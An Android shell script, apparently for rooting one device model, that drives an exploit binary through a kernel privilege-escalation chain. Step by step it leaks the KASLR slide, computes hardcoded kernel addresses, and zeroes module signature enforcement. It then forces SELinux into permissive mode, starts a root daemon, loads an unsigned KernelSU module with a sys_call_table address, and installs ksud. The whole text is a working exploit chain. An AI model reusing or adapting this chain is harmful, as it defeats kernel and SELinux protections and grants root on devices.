#!/system/bin/sh
# ksu_jb.sh — PD1981 8.17.34: after-reboot chain to bring up KernelSU in jailbreak mode
#   1) --dry  : perf KASLR slide leak
#   2) --raw  : zero sig_enforce (unsigned ko load gate)   [best effort; euidw also writes it via sysfs]
#   3) --euidw --permissive : euid=0 + SELinux permissive
#   4) --capw-root --capw-daemon : caps + sud daemon
#   5) kotool reloc (.34 syms) + insmod ksu_dev_ok_34.ko + module params
#   6) install ksud bridge/real, mgr_appid, verify `ksu -c id`
# NOTE: sig_enforce sysfs is unreadable (EACCES) while Enforcing -> check it AFTER permissive.
D=/data/local/tmp
L=$D/jb.log
: > $L
say() { echo "[$(date +%H:%M:%S)] $*" | tee -a $L; }

u=$(cut -d. -f1 /proc/uptime 2>/dev/null)
case "$u" in ''|*[!0-9]*) u=60 ;; esac
if [ "$u" -lt 50 ]; then say "uptime ${u}s -> wait $((50-u))s"; sleep $((50-u)); fi

DRY=$($D/gl34 --dry --stackfl 2>&1)
SLIDE=$(echo "$DRY" | sed -n 's/.*slide *= *\(0x[0-9a-fA-F]*\).*/\1/p' | head -1)
TEXT=$(echo "$DRY"  | sed -n 's/.*_text=\(0x[0-9a-fA-F]*\).*/\1/p' | head -1)
say "slide=$SLIDE text=$TEXT"
[ -z "$SLIDE" ] && { say "FAIL: no slide"; exit 1; }

SIG=$($D/kotool add 0xffffff800ac84130 $SLIDE)
SCT=$($D/kotool add $TEXT 0x17808a8)
say "sig=$SIG sct=$SCT"

# 1) sig_enforce zero (best effort; verdict must be read after permissive)
say "1/6 sig_enforce zero (raw)"
(setsid $D/gl34 --raw $SIG 0 --attempts 1 --stackfl --log $D/k1.log </dev/null >/dev/null 2>&1 &)
sleep 20

# 2) euidw -> permissive
say "2/6 euidw permissive"
(setsid $D/gl34 --euidw --permissive --attempts 1 --stackfl --log $D/e1.log </dev/null >/dev/null 2>&1 &)
sleep 20
if [ "$(getenforce 2>/dev/null)" != "Permissive" ]; then
  say "MISS euidw (need reboot)"; exit 5
fi
say "permissive OK"
SE=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)
say "sig_enforce readback = $SE"
if [ "$SE" != "N" ]; then say "FAIL: sig_enforce not zero"; exit 4; fi

# 3) capw-root -> caps daemon   (same-boot retry: floff picks another zero area of our kernel stack)
say "3/6 capw-root daemon"
CAPW_OK=0
for CFG in 0 0x800 0x1000 0x1800; do
  say "   capw try floff=$CFG"
  (setsid $D/gl34 --capw-root --capw-daemon --capval 2 --attempts 1 --stackfl --floff $CFG --log $D/c1.log </dev/null >/dev/null 2>&1 &)
  sleep 22
  if $D/sud --status >/dev/null 2>&1; then CAPW_OK=1; break; fi
done
if [ "$CAPW_OK" != "1" ]; then
  say "MISS capw (need reboot)"; exit 6
fi
say "daemon OK: $($D/sud -c id 2>&1 | head -1)"

# 4) reloc + insmod (.34 syms + .34 CRC ko)
say "4/6 kotool reloc"
$D/kotool reloc $D/ksu_dev_ok_34.ko $D/syms34.txt $SLIDE $D/su_rt.ko || { say "FAIL reloc"; exit 7; }
say "insmod"
$D/sud -c "insmod $D/su_rt.ko allow_shell=1 text_base=$TEXT sys_call_table_addr=$SCT" 2>&1 | tee -a $L
sleep 2
MOD=$(grep -a '^kernelsu' /proc/modules 2>/dev/null | head -1 | cut -d' ' -f1)
[ -z "$MOD" ] && MOD=$(grep -a '^su' /proc/modules 2>/dev/null | head -1 | cut -d' ' -f1)
if [ -z "$MOD" ]; then say "FAIL: module not loaded"; exit 8; fi
say "module=$MOD"

# 5) params
say "5/6 params"
for kv in sct_apply=1 dev_iter=1 skip_enforce=1 hook_only=0; do
  p=${kv%%=*}; v=${kv#*=}
  echo "$v" > $D/p
  $D/sud -c "cp $D/p /sys/module/$MOD/parameters/$p"
done
echo 2 > $D/p
$D/sud -c "cp $D/p /sys/module/$MOD/parameters/ksu_boot"
sleep 3
say "init_stage=$(cat /sys/module/$MOD/parameters/init_stage 2>/dev/null)"

# 6) ksud install + mgr_appid + verify
say "6/6 ksud install"
$D/sud -c "mkdir -p /data/adb/ksu/bin"
$D/sud -c "cp $D/ksud_bridge /data/adb/ksu/bin/ksu-bridge"
$D/sud -c "cp $D/ksud.real /data/adb/ksud.real"
$D/sud -c "cp $D/ksud.real /data/adb/ksud"
for f in /data/adb/ksu/bin/ksu-bridge /data/adb/ksud /data/adb/ksud.real; do
  $D/sud -c "chmod 755 $f"
done
MGR=$($D/sud -c "dumpsys package me.weishu.kernelsu" 2>/dev/null | sed -n 's/.*userId=\([0-9][0-9]*\).*/\1/p' | head -1)
if [ -n "$MGR" ]; then
  echo "$MGR" > $D/mgrappid
  $D/sud -c "cp $D/mgrappid /sys/module/$MOD/parameters/mgr_appid" && say "mgr_appid=$MGR"
fi
sleep 1
say "verify: $($D/ksu -c id 2>&1 | head -1)"
# cleanup: leftover gl34 exploit children spin on CPU (load ~20). Safe to kill once kernelsu is live.
GP=$($D/ksu -c "ps -A -o PID,NAME" 2>/dev/null | awk '$2=="gl34"{print $1}' | tr '\n' ' ')
if [ -n "$GP" ]; then $D/ksu -c "kill -9 $GP" >/dev/null 2>&1; say "cleanup gl34: $GP"; fi
say "DONE"
